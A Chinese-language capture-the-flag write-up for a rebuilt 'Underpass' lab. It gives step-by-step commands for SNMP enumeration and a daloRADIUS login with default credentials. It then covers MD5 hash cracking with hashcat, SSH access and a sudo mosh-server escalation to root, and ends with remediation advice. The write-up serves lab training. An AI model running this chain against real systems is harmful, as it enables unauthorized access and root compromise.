# Underpass — Writeup

## 1. 初始侦察

以下命令在 AttackBox 攻击沙箱中执行。将 \`TARGET_IP\` 替换为当前靶机实例的 IP：

~~~bash
$ TARGET_IP=10.10.10.10
$ nmap -sC -sV -p 22,80 "$TARGET_IP"
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH
80/tcp open  http    Apache httpd
~~~

TCP 扫描只发现 SSH 和 HTTP。不要据此认定目标没有其他网络服务，再检查 UDP 端口：

~~~bash
$ nmap -sU -sV -p 161 "$TARGET_IP"
PORT    STATE SERVICE VERSION
161/udp open  snmp    SNMP service
~~~

SNMP（Simple Network Management Protocol）用于读取网络设备和主机的管理信息。当前服务允许通过 community string \`public\` 读取系统信息：

~~~bash
$ snmpwalk -v2c -c public "$TARGET_IP" 1.3.6.1.2.1.1
SNMPv2-MIB::sysContact.0 = STRING: operations@underpass.test
SNMPv2-MIB::sysName.0 = STRING: UnDerPass.internal is the only daloRADIUS server in the basin!
~~~

关键线索是 \`sysName\` 中出现的 daloRADIUS。它是一套用于管理 FreeRADIUS 用户和配置的 Web 管理平台。SNMP 没有直接提供 Web 登录凭据，但它帮助我们确定接下来应该调查的业务系统。

## 2. 发现 daloRADIUS Web 管理页面

先查看 HTTP 首页：

~~~bash
$ curl -i "http://$TARGET_IP/"
HTTP/1.1 200 OK
Server: Apache
~~~

首页是 Apache 默认页面，没有直接链接到业务应用。结合 SNMP 返回的产品名称，检查常见的部署目录：

~~~bash
$ curl -i "http://$TARGET_IP/daloradius/"
HTTP/1.1 403 Forbidden
~~~

403 表示服务器拒绝列出该目录，并不等同于目录不存在。继续访问应用中的 Operator 登录页面：

~~~bash
$ TARGET="http://$TARGET_IP"
$ BASE="$TARGET/daloradius/app/operators"
$ curl -i "$BASE/login.php"
HTTP/1.1 200 OK
~~~

页面显示 daloRADIUS 版本为 \`2.2 beta\`。daloRADIUS 将 Operator 管理界面与普通用户 Portal 分开；本题需要检查的是 Operator 界面，因为它能够查看 RADIUS 用户记录。

## 3. 登录 Operator 界面

当前镜像使用的是上游 daloRADIUS 2.2 beta。该版本随附的 MariaDB 初始化 SQL 中包含默认 Operator 记录：

- Username：\`administrator\`
- Password：\`radius\`

这是上游初始化数据中的默认账户，不是通过暴力破解得到的密码。可以在浏览器中使用该凭据登录。若使用 curl，需要先保留 PHP Session Cookie，并从登录表单读取 CSRF token：

~~~bash
$ curl -sS -c cookies.txt "$BASE/login.php" -o login.html
$ grep -oP 'name="csrf_token" type="hidden" value="\K[^"]+' login.html
~~~

将输出的 token 保存到变量，再提交登录表单：

~~~bash
$ TOKEN=$(grep -oP 'name="csrf_token" type="hidden" value="\K[^"]+' login.html)
$ curl -sS -b cookies.txt -c cookies.txt -L \
    --data-urlencode "operator_user=administrator" \
    --data-urlencode "operator_pass=radius" \
    --data-urlencode "csrf_token=$TOKEN" \
    --data-urlencode "location=default" \
    "$BASE/dologin.php" -o dashboard.html
$ grep -o "daloRADIUS" dashboard.html | head
daloRADIUS
~~~

成功登录后，查看 RADIUS 用户列表：

~~~bash
$ curl -sS -b cookies.txt "$BASE/mng-list-all.php" -o users.html
$ grep -oE '.{0,120}svcMosh.{0,300}' users.html
~~~

列表中有一个名为 \`svcMosh\` 的用户记录，其密码属性为 \`MD5-Password\`。页面显示的 32 位十六进制值是密码摘要，不是明文密码：

~~~text
svcMosh
412DD4759978ACFCC81DEAB01B382403
~~~

这里要区分两个身份体系：\`administrator\` 是 daloRADIUS 的 Operator 账户；\`svcMosh\` 是 RADIUS 用户记录。后者的凭据还需要通过离线分析确认能否用于 Linux 登录。

## 4. 离线恢复 svcMosh 的密码

当前记录使用的是原始 MD5 摘要。将它保存到文件，再使用 Hashcat 的 raw MD5 模式进行字典匹配：

~~~bash
$ printf '%s\n' '412DD4759978ACFCC81DEAB01B382403' > svcMosh.hash
$ hashcat -m 0 -a 0 svcMosh.hash /usr/share/wordlists/rockyou.txt
~~~

若 RockYou 字典仍为 gzip 压缩格式，先解压后再运行 Hashcat。恢复结果为：

~~~text
412DD4759978ACFCC81DEAB01B382403:underwaterfriends
~~~

\`-m 0\` 表示 raw MD5。此处的关键并不是 MD5 本身存在碰撞，而是服务账户使用了可由常见字典恢复的弱口令。

## 5. 使用恢复的凭据登录 SSH

现在有了用户名和明文密码，可以尝试 SSH 登录。Linux 用户名区分大小写，必须使用 \`svcMosh\` 的原始大小写：

~~~bash
$ ssh "svcMosh@$TARGET_IP"
svcMosh@10.10.10.10's password: underwaterfriends
$ id -un
svcMosh
~~~

确认当前会话身份后，读取 User Flag：

~~~bash
$ cat /home/svcMosh/user.txt
TTP{...}
~~~

这里的 \`TTP{...}\` 是当前实例返回的 User Flag 占位符。提交时使用实际读取到的值。

## 6. 枚举 sudo 授权

先查看当前用户允许执行的高权限命令：

~~~bash
$ sudo -l
Matching Defaults entries for svcMosh on localhost:
    env_reset, mail_badpass, secure_path=..., use_pty

User svcMosh may run the following commands on localhost:
    (ALL) NOPASSWD: /usr/bin/mosh-server
~~~

授权规则允许 \`svcMosh\` 免密以任意用户身份运行指定的 Mosh 服务端程序。这里真正需要理解的是 Mosh 的客户端/服务端工作方式：SSH 用于启动远端 Mosh 服务端并协商会话密钥，终端数据随后通过 UDP 传输。

当前 TTP 镜像将 Mosh 服务端端口固定为 UDP 60002，便于在容器网络中稳定验证。原始主机使用动态分配的高位 UDP 端口；这是本地重建的运行差异。

## 7. 启动 root Mosh 服务端

仍在目标机的 \`svcMosh\` SSH Shell 中执行：

~~~bash
$ sudo /usr/bin/mosh-server new -p 60002
MOSH CONNECT 60002 <MOSH_KEY>
~~~

服务端输出包含 UDP 端口和会话密钥。将实际输出的密钥保存下来；不要把尖括号中的占位文本原样输入。

接下来回到 AttackBox 的另一个终端，使用相同的密钥连接目标 Mosh 服务端：

~~~bash
$ MOSH_KEY='<MOSH_KEY>' mosh-client "$TARGET_IP" 60002
~~~

Mosh 会建立交互式终端。由于服务端是通过 sudo 以 root 身份启动的，该会话的权限也属于 root。验证身份：

~~~bash
root@underpass:~# id
uid=0(root) gid=0(root) groups=0(root)
~~~

读取 Root Flag：

~~~bash
root@underpass:~# cat /root/root.txt
TTP{...}
~~~

输出中的 \`TTP{...}\` 是当前实例的 Root Flag。提交本次靶机实际返回的完整值。

## 8. 漏洞根因与修复

这条攻击链由多个独立的配置问题组成：

1. **SNMP 信息暴露**：未认证的 community string \`public\` 可以读取包含业务线索的系统信息。应限制 SNMP 访问来源，使用 SNMPv3 的认证与加密，并最小化可读 OID。
2. **默认 Operator 凭据**：上游初始化账户 \`administrator/radius\` 未被更改。部署后应删除或更换默认凭据，并限制管理界面的网络可达范围。
3. **弱 RADIUS 密码**：用户凭据以 MD5-Password 形式存储，弱口令可通过离线字典恢复。应使用高熵口令，并根据 RADIUS 部署需求选择合适的认证与密码存储方式。
4. **sudo 授权过宽**：允许低权限账户以 root 身份启动 Mosh 服务端，等同于提供了一个 root 交互式终端入口。应避免把可启动特权交互会话的程序授予普通用户。

## 当前镜像与原题的差异

当前镜像使用 Ubuntu 22.04 和上游 daloRADIUS 2.2 beta，应用源代码固定在提交 \`2777cb880aa738d0efcc6d4c0b1d6483cdcede6a\`。SNMP 的系统名称保留了原题用于识别 daloRADIUS 的线索；Operator 默认凭据来自上游 SQL 初始化记录。

当前镜像未启动 FreeRADIUS NAS 认证守护进程，因此这里验证的是真实 daloRADIUS 管理界面、MariaDB RADIUS 记录、SSH 和 Mosh 权限边界，不应将其描述为完整的生产 RADIUS 部署。

## 参考资料

- 0xdf, [HTB: UnderPass](https://0xdf.gitlab.io/2025/05/10/htb-underpass.html)：原题 SNMP、daloRADIUS、凭据恢复和 Mosh 提权链。
- [daloRADIUS — pinned upstream version.php](https://github.com/lirantal/daloradius/blob/2777cb880aa738d0efcc6d4c0b1d6483cdcede6a/app/common/includes/version.php)
- [daloRADIUS — default Operator record in MariaDB seed](https://github.com/lirantal/daloradius/blob/2777cb880aa738d0efcc6d4c0b1d6483cdcede6a/contrib/db/mariadb-daloradius.sql#L10187)
- [Net-SNMP documentation](https://www.net-snmp.org/docs/)
- [Hashcat example hashes — MD5](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [Mosh — the mobile shell](https://mosh.org/)
